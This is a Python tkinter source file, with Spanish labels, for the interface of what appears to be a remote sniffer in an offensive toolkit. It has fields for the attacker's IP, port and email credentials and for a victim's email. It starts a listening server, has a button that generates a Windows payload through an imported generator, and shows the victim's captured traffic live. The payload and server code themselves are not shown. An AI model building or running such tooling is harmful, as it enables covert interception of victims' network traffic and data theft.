#!/usr/bin/env python3
# sniffer_ui.py - Interfaz gráfica para el Sniffer (CORREGIDO)

import tkinter as tk
from tkinter import ttk, messagebox, filedialog
import threading
import os
import subprocess
import platform
import shutil

class SnifferUI:
    def __init__(self, parent, tab, ip_var, puerto_var, email_atacante, password_email, email_victima):
        self.parent = parent
        self.root = parent.root
        self.tab = tab
        self.ip_var = ip_var
        self.puerto_var = puerto_var
        self.email_atacante = email_atacante
        self.password_email = password_email
        self.email_victima = email_victima
        self.servidor = None
        self.running = False

    def crear_interfaz(self):
        """Crea la interfaz gráfica del sniffer"""
        frame = ttk.LabelFrame(self.tab, text="Sniffer Remoto - Captura de Tráfico", padding=10)
        frame.pack(fill='both', expand=True, padx=10, pady=10)

        # Configuración del servidor
        config_frame = ttk.LabelFrame(frame, text="Configuración", padding=10)
        config_frame.pack(fill='x', padx=10, pady=5)

        ttk.Label(config_frame, text="IP del Atacante:").grid(row=0, column=0, padx=5, pady=5)
        ttk.Entry(config_frame, textvariable=self.ip_var, width=20).grid(row=0, column=1, padx=5, pady=5)

        ttk.Label(config_frame, text="Puerto:").grid(row=0, column=2, padx=5, pady=5)
        ttk.Spinbox(config_frame, from_=1, to=65535, textvariable=self.puerto_var, width=8).grid(row=0, column=3, padx=5, pady=5)

        ttk.Button(config_frame, text="▶ Iniciar Servidor", command=self.iniciar_servidor).grid(row=0, column=4, padx=5, pady=5)
        ttk.Button(config_frame, text="⏹ Detener Servidor", command=self.detener_servidor).grid(row=0, column=5, padx=5, pady=5)

        # Estado
        estado_frame = ttk.LabelFrame(frame, text="Estado", padding=10)
        estado_frame.pack(fill='x', padx=10, pady=5)
        self.lbl_estado = ttk.Label(estado_frame, text="● Servidor no iniciado", foreground='red')
        self.lbl_estado.pack(side='left', padx=10)
        
        ttk.Label(estado_frame, text="Windows: Instalar Npcap y Scapy | Ejecutar como Administrador", foreground='yellow').pack(side='right')

        # Generar payload
        gen_frame = ttk.LabelFrame(frame, text="Generar Payload", padding=10)
        gen_frame.pack(fill='x', padx=10, pady=5)

        btn_frame = ttk.Frame(gen_frame)
        btn_frame.pack(fill='x', pady=5)

        ttk.Button(btn_frame, text="🪟 Generar .py (Windows)", command=self.generar_py_windows).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="📂 Abrir Carpeta", command=self.abrir_carpeta).pack(side='left', padx=5)

        # Logs en tiempo real
        logs_frame = ttk.LabelFrame(frame, text="📡 Tráfico Capturado (Tiempo Real)", padding=10)
        logs_frame.pack(fill='both', expand=True, padx=10, pady=5)

        self.txt_logs = tk.Text(logs_frame, height=15, bg='#1a1a1a', fg='#00ff00', font=('Consolas', 9))
        self.txt_logs.pack(fill='both', expand=True)

        scroll = ttk.Scrollbar(self.txt_logs)
        scroll.pack(side='right', fill='y')
        self.txt_logs.config(yscrollcommand=scroll.set)
        scroll.config(command=self.txt_logs.yview)

        self.txt_logs.insert(tk.END, "=== SNIFFER REMOTO ===\n")
        self.txt_logs.insert(tk.END, "Esperando conexión de la víctima...\n\n")

    def agregar_log(self, texto):
        """Agrega texto al log de forma segura"""
        def _agregar():
            if self.txt_logs.winfo_exists():
                self.txt_logs.insert(tk.END, texto + "\n")
                self.txt_logs.see(tk.END)
        self.root.after(0, _agregar)

    def iniciar_servidor(self):
        """Inicia el servidor receptor"""
        if self.running:
            self.agregar_log("[!] Servidor ya está corriendo")
            return
        
        try:
            from modules.sniffer.sniffer_server import SnifferServer
            
            self.running = True
            self.servidor = SnifferServer(host='0.0.0.0', puerto=self.puerto_var.get())
            # El callback debe recibir 4 parámetros (host, data, timestamp, payload)
            self.servidor.set_callback(self.mostrar_paquete)
            
            self.hilo_servidor = threading.Thread(target=self.servidor.start, daemon=True)
            self.hilo_servidor.start()
            
            self.agregar_log(f"[✓] Servidor iniciado en puerto {self.puerto_var.get()}")
            self.lbl_estado.config(text=f"● Servidor activo en puerto {self.puerto_var.get()}", foreground='green')
            
        except Exception as e:
            self.agregar_log(f"[✗] Error: {str(e)}")
            self.running = False

    def detener_servidor(self):
        """Detiene el servidor"""
        if self.servidor:
            self.servidor.stop()
            self.running = False
            self.agregar_log("[✓] Servidor detenido")
            self.lbl_estado.config(text="● Servidor detenido", foreground='red')

    def mostrar_paquete(self, host, data, timestamp, payload=""):
        """Muestra un paquete recibido en tiempo real"""
        # Este método recibe 4 parámetros del servidor
        linea = f"[{timestamp}] {host}: {data}"
        self.agregar_log(linea)
        if payload:
            self.agregar_log(f"           └─ PAYLOAD: {payload[:150]}")

    def generar_py_windows(self):
        """Genera payload para Windows"""
        try:
            from modules.sniffer.sniffer_generator import SnifferGenerator
            ruta, msg = SnifferGenerator.generar_instrucciones_windows(self.ip_var.get(), self.puerto_var.get())
            if ruta:
                messagebox.showinfo("Éxito", f"Payload generado:\n{ruta}")
                self.abrir_carpeta()
            else:
                messagebox.showerror("Error", msg)
        except Exception as e:
            messagebox.showerror("Error", str(e))

    def abrir_carpeta(self):
        """Abre la carpeta de payloads"""
        if os.path.exists("payloads/sniffer"):
            if platform.system() == 'Windows':
                os.startfile("payloads/sniffer")
            else:
                subprocess.Popen(["xdg-open", "payloads/sniffer"])